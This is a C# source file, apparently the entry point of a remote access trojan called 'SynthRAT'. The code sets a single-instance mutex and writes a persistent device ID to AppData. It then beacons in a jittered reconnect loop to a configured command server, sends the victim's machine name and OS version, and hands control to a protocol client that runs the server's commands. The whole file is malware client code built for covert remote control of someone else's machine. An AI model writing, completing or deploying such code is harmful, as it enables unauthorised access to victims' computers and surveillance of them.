using System;
using System.IO;
using System.Threading;
using System.Threading.Tasks;

namespace SynthRAT.Payload
{
    internal static class Program
    {
        private const string Host = BuildProps.ServerHost;
        private const int    Port = BuildProps.ServerPort;

        private static string GetOrCreateDeviceId()
        {
            try
            {
                var dir = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                    "SynthRAT");
                Directory.CreateDirectory(dir);
                var path = Path.Combine(dir, "device_id.txt");
                if (File.Exists(path))
                {
                    var existing = File.ReadAllText(path).Trim();
                    if (!string.IsNullOrEmpty(existing)) return existing;
                }
                var id = Guid.NewGuid().ToString();
                File.WriteAllText(path, id);
                return id;
            }
            catch
            {
                return Guid.NewGuid().ToString();
            }
        }

        private static async Task<int> Main(string[] args)
        {
            using var mutex = new Mutex(true, "Global\\SynthRAT_Payload", out bool isFirst);
            if (!isFirst) return 0;

            // Start the live perf-counter sampler. Runs on a background thread
            // and keeps CPU / RAM / disk / network metrics up to date for the
            // `info` command to read from.
            SynthRAT.SystemState.Instance.Start();

            var deviceId = GetOrCreateDeviceId();
            using var cts = new CancellationTokenSource();
            var rng = new Random();
            while (!cts.IsCancellationRequested)
            {
                try
                {
                    using var client = new ProtocolClient(Host, Port);
                    await client.ConnectAsync(cts.Token);
                    await client.SendAsync(
                        $"DEVICE|{deviceId}|Windows|{Environment.MachineName}|{Environment.OSVersion.VersionString}|0");
                    await client.RunAsync(cts.Token);
                }
                catch { /* retry */ }
                await Task.Delay(TimeSpan.FromSeconds(30 + rng.Next(0, 30)), cts.Token);
            }
            return 0;
        }
    }
}
